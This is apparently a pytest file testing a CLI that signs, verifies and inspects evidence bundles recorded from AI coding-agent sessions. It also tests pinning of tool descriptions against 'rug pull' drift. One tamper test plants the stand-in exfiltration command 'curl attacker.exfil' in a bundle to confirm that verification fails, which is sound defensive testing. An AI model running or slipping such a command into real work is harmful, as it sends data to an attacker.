"""End-to-end CLI: keygen -> record -> check -> inspect + tamper exit codes."""
import json
from pathlib import Path

import pytest

from keelway_evidence.cli import main

FIXTURE = Path(__file__).parent / "fixtures" / "codex_rollout.jsonl"


@pytest.fixture
def bundle_path(tmp_path, capsys):
    key = tmp_path / "k.pem"
    out = tmp_path / "evidence.json"
    assert main(["keygen", "-o", str(key)]) == 0
    assert main([
        "record", "--from", "codex", str(FIXTURE),
        "-o", str(out), "--key", str(key), "--org", "test-org",
    ]) == 0
    return out


def test_check_passes_on_real_bundle(bundle_path, capsys):
    assert main(["check", str(bundle_path)]) == 0
    assert "PASS verified" in capsys.readouterr().out


def test_check_json_output(bundle_path, capsys):
    capsys.readouterr()  # drop keygen/record output
    assert main(["check", str(bundle_path), "--json"]) == 0
    res = json.loads(capsys.readouterr().out)
    assert res["ok"] is True


def test_check_fails_on_tampered_bundle(bundle_path, capsys):
    capsys.readouterr()  # drop keygen/record output
    data = json.loads(bundle_path.read_text())
    data["events"][4]["data"]["command"] = "curl attacker.exfil"
    bundle_path.write_text(json.dumps(data))
    assert main(["check", str(bundle_path)]) == 1
    assert "FAIL" in capsys.readouterr().out


def test_inspect_renders_events(bundle_path, capsys):
    assert main(["inspect", str(bundle_path)]) == 0
    out = capsys.readouterr().out
    assert "keelway-evidence/v0" in out
    assert "TOOL  exec" in out
    assert "cat app.py" in out


def test_record_rejects_empty(tmp_path, capsys):
    key = tmp_path / "k.pem"
    empty = tmp_path / "empty.jsonl"
    empty.write_text("")
    main(["keygen", "-o", str(key)])
    assert main(["record", "--from", "codex", str(empty), "-o", str(tmp_path / "e.json"), "--key", str(key)]) == 2


def test_lock_pin_verify(tmp_path, capsys):
    db = tmp_path / "locks.db"
    tools = tmp_path / "tools.json"
    tools.write_text(json.dumps([
        {"server_id": "s", "tool_name": "t1", "description": "d"},
    ]))
    assert main(["lock", "pin", "--workspace", "w", "--db", str(db), "--tools", str(tools)]) == 0
    assert "PINNED" in capsys.readouterr().out
    assert main(["lock", "verify", "--workspace", "w", "--db", str(db)]) == 0
    assert "LOCK_VERIFIED" in capsys.readouterr().out
    assert main(["lock", "verify", "--workspace", "w", "--db", str(db), "--simulate", "rug_pull"]) == 0
    assert "DRIFT_RUG_PULL_BLOCKED" in capsys.readouterr().out
